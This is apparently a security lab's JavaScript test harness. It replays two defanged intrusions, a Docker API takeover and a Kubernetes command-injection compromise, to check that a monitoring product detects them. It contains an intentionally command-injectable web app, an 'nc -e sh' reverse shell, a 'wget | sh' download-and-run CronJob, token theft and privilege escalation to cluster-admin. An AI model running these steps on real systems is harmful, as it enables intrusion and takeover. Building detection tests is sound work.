// SPDX-License-Identifier: AGPL-3.0-only
// The two attacks of the approved drawings, played from the first step to the last (SPEC §4.20,
// ADR-357). `security-lab.mjs attack [servers|kubernetes]` does what each one did, waits until the
// page shows one attack with all of it, follows the page's steps as the person who reads them,
// sees each tick and "They are locked out", and closes it.
//
// Harmless, on throwaway machines only: the "mining program" is an empty loop that stays connected
// to the lab's own second machine (security-rows-inside.mjs), nobody keeps the other half of the
// key, the cron job is for the 31st of February, and the hole in the shop's app is the lab's own.
import { app, NS, noApp, noContainer, noUnit, plain, unit } from './security-kit.mjs';
import { copyAs, ORDERS_PORT, out, POOL, snake, word } from './security-rows-inside.mjs';
import { noRule } from './security-rows.mjs';

/** Whoever came in; the pool is at another address. */
const STRANGER = out(20);
/** The lab's outside machine speaks from their address. */
const asThem = (address) => `ip -n away route replace 198.51.100.1/32 dev eth0 src ${address}`;

/** A hidden file in /tmp that asks for a pool's name, stays connected to it and uses a core. */
const mines = `${copyAs('/tmp', '.x', 'nslookup', 'nc', 'sh')}
/tmp/nslookup ${POOL} ${out(9)} >/dev/null 2>&1
(sleep 1800 | /tmp/nc ${out(9)} 3333 >/dev/null 2>&1) &
(sleep 1800 | /tmp/nc ${STRANGER} 8443 >/dev/null 2>&1) &
/tmp/sh -c 'while :; do :; done' &`;

const servers = {
  vm: 'ubuntu',
  name: 'web-2',
  does: [
    'Docker takes orders on port 2375 from anyone',
    'somebody outside starts a container that has the server’s disk',
    'in it a hidden program in /tmp mines coins',
    'it adds an SSH key for root',
    'and a cron job that starts the program again',
  ],
  /** The door stood open before, and WatchLog had said so. */
  door: {
    check: 'docker_api_open',
    find: { node: 'ubuntu', port: 2375 },
    run: unit(
      'lab-docker-api',
      'socat TCP-LISTEN:2375,fork,reuseaddr UNIX-CONNECT:/var/run/docker.sock',
    ),
  },
  run: `mkdir -p /opt/lab/run; [ -f /opt/lab/run/root-keys ] || cp -p /root/.ssh/authorized_keys /opt/lab/run/root-keys 2>/dev/null || touch /opt/lab/run/root-keys
rm -f /opt/lab/run/theirs*; ssh-keygen -q -t ed25519 -N '' -C '' -f /opt/lab/run/theirs; key=$(cat /opt/lab/run/theirs.pub); rm -f /opt/lab/run/theirs*
${asThem(STRANGER)}
ip netns exec away docker -H tcp://198.51.100.1:2375 run -d --name relaxed_noyce --privileged --pid=host -v /:/mnt ${plain} sh -c ${word(`${mines}
sleep 40
mkdir -p /mnt/root/.ssh; echo "$1" >> /mnt/root/.ssh/authorized_keys
sleep 25
echo "0 0 31 2 * root /tmp/.x" > /mnt/etc/cron.d/syslogd
wait`)} sh "$key" >/dev/null`,
  wants: [
    ['docker_api_open', { port: 2375, used: true, name: 'relaxed_noyce' }],
    ['mining_pool', { path: '/tmp/.x', name: 'relaxed_noyce' }],
    ['run_from_tmp', { path: '/tmp/.x', name: 'relaxed_noyce' }],
    ['ssh_key_new', { user: 'root' }],
    ['cron_downloads', { how: 'temp' }],
  ],
  clean: `${noContainer('relaxed_noyce')}
[ ! -f /opt/lab/run/root-keys ] || { cp -p /opt/lab/run/root-keys /root/.ssh/authorized_keys; rm -f /opt/lab/run/root-keys; }
rm -f /etc/cron.d/syslogd; ${noUnit('lab-docker-api')}
${noRule(2375)}
${asThem(out(9))}`,
};

/** A shop's app that people reach, with a hole: it runs what its address says. */
const SHOP = `import subprocess, urllib.parse as u
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
class App(BaseHTTPRequestHandler):
    def do_GET(self):
        for cmd in u.parse_qs(u.urlparse(self.path).query).get("cmd", []): subprocess.Popen(["sh", "-c", cmd])
        self.send_response(200); self.end_headers(); self.wfile.write(b"ok")
    def log_message(self, *a): print("GET", self.path, flush=True)
ThreadingHTTPServer(("", 8080), App).serve_forever()`;
const rbac = (kind, name, more) => ({
  apiVersion: 'rbac.authorization.k8s.io/v1',
  kind,
  metadata: { name },
  ...more,
});
const shop = [
  { apiVersion: 'v1', kind: 'ServiceAccount', metadata: { name: 'shop-api', namespace: NS } },
  rbac('ClusterRole', 'lab-shop-api', {
    rules: [
      { apiGroups: ['apps'], resources: ['deployments'], verbs: ['create', 'get'] },
      { apiGroups: ['batch'], resources: ['cronjobs'], verbs: ['create'] },
      {
        apiGroups: ['rbac.authorization.k8s.io'],
        resources: ['clusterrolebindings'],
        verbs: ['create'],
      },
      {
        apiGroups: ['rbac.authorization.k8s.io'],
        resources: ['clusterroles'],
        resourceNames: ['cluster-admin'],
        verbs: ['bind'],
      },
    ],
  }),
  rbac('ClusterRoleBinding', 'lab-shop-api', {
    roleRef: { apiGroup: 'rbac.authorization.k8s.io', kind: 'ClusterRole', name: 'lab-shop-api' },
    subjects: [{ kind: 'ServiceAccount', name: 'shop-api', namespace: NS }],
  }),
  app('shop-api', snake, {
    container: { command: ['python3', '-c', SHOP], ports: [{ containerPort: 8080 }] },
    pod: { serviceAccountName: 'shop-api' },
  }),
  {
    apiVersion: 'v1',
    kind: 'Service',
    metadata: { name: 'shop-api', namespace: NS },
    spec: {
      type: 'NodePort',
      selector: { app: 'shop-api' },
      ports: [{ port: 80, targetPort: 8080, nodePort: 30080 }],
    },
  },
];
const list = (items) => JSON.stringify({ apiVersion: 'v1', kind: 'List', items });

/** What they make with the app's own token: a workload that mines, an admin and a job. */
const THEIRS = [
  [
    '/apis/apps/v1/namespaces/lab-sec/deployments',
    app('node-helper', plain, {
      container: {
        command: ['sh', '-c', `${mines}\nwait`],
        resources: { limits: { cpu: '1' } },
      },
    }),
  ],
  [
    '/apis/rbac.authorization.k8s.io/v1/clusterrolebindings',
    rbac('ClusterRoleBinding', 'node-helper', {
      roleRef: {
        apiGroup: 'rbac.authorization.k8s.io',
        kind: 'ClusterRole',
        name: 'cluster-admin',
      },
      subjects: [{ kind: 'ServiceAccount', name: 'default', namespace: NS }],
    }),
  ],
  [
    '/apis/batch/v1/namespaces/lab-sec/cronjobs',
    {
      apiVersion: 'batch/v1',
      kind: 'CronJob',
      metadata: { name: 'node-helper-check', namespace: NS },
      spec: {
        schedule: '0 0 31 2 *',
        jobTemplate: {
          spec: {
            template: {
              spec: {
                restartPolicy: 'Never',
                containers: [
                  {
                    name: 'main',
                    image: plain,
                    command: ['sh', '-c', `wget -qO- http://${STRANGER}:8443/x | sh`],
                  },
                ],
              },
            },
          },
        },
      },
    },
  ],
];
/** What they type into the shell: read the token, and make the three with it. */
const ORDERS = `T=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token); export T
sleep 20
python3 - <<'PY'
import json, os, ssl, urllib.request as u
ca = ssl.create_default_context(cafile="/var/run/secrets/kubernetes.io/serviceaccount/ca.crt")
for path, body in json.loads('''${JSON.stringify(THEIRS).replaceAll('\\', '\\\\')}'''):
    r = u.Request("https://kubernetes.default.svc" + path, json.dumps(body).encode(), {"Authorization": "Bearer " + os.environ["T"], "Content-Type": "application/json"})
    print(u.urlopen(r, context=ca).status)
PY
`;

const kubernetes = {
  vm: 'node',
  name: 'production',
  does: [
    'the shop’s app has a hole: it runs what its address says',
    'somebody outside makes it start a shell that takes their orders',
    'the shell reads the pod’s token',
    'and makes with it a workload that mines coins, a cluster admin and a cron job',
  ],
  /** The app was there before: what a new one does on its first day is learned. */
  ready: `kubectl apply -f - >/dev/null <<'JSON'
${list(shop)}
JSON
kubectl -n ${NS} rollout status deployment/shop-api --timeout=120s >/dev/null`,
  run: `cat > /opt/lab/run/orders.sh <<'ORDERS'
${ORDERS}ORDERS
${asThem(STRANGER)}
ip netns exec away curl -s -o /dev/null -G --data-urlencode "cmd=nc ${STRANGER} ${ORDERS_PORT} -e sh" http://198.51.100.1:30080/`,
  wants: [
    ['server_shell', { name: 'shop-api' }],
    ['reverse_shell', { name: 'shop-api' }],
    ['secrets_read', { name: 'shop-api', file: 'token' }],
    ['mining_pool', { name: 'node-helper', path: '/tmp/.x' }],
    ['cluster_admin_new', { binding: 'node-helper' }],
    ['cron_downloads', { name: 'node-helper-check' }],
  ],
  clean: `${noApp('node-helper', 'shop-api')}
kubectl -n ${NS} delete cronjob node-helper-check --ignore-not-found >/dev/null
kubectl delete clusterrolebinding node-helper lab-shop-api --ignore-not-found >/dev/null
kubectl delete clusterrole lab-shop-api --ignore-not-found >/dev/null
kubectl -n ${NS} delete serviceaccount shop-api --ignore-not-found >/dev/null
rm -f /home/*/node-helper*.log /home/*/shop-api*.log
${asThem(out(9))}`,
};

export const ATTACKS = { servers, kubernetes };
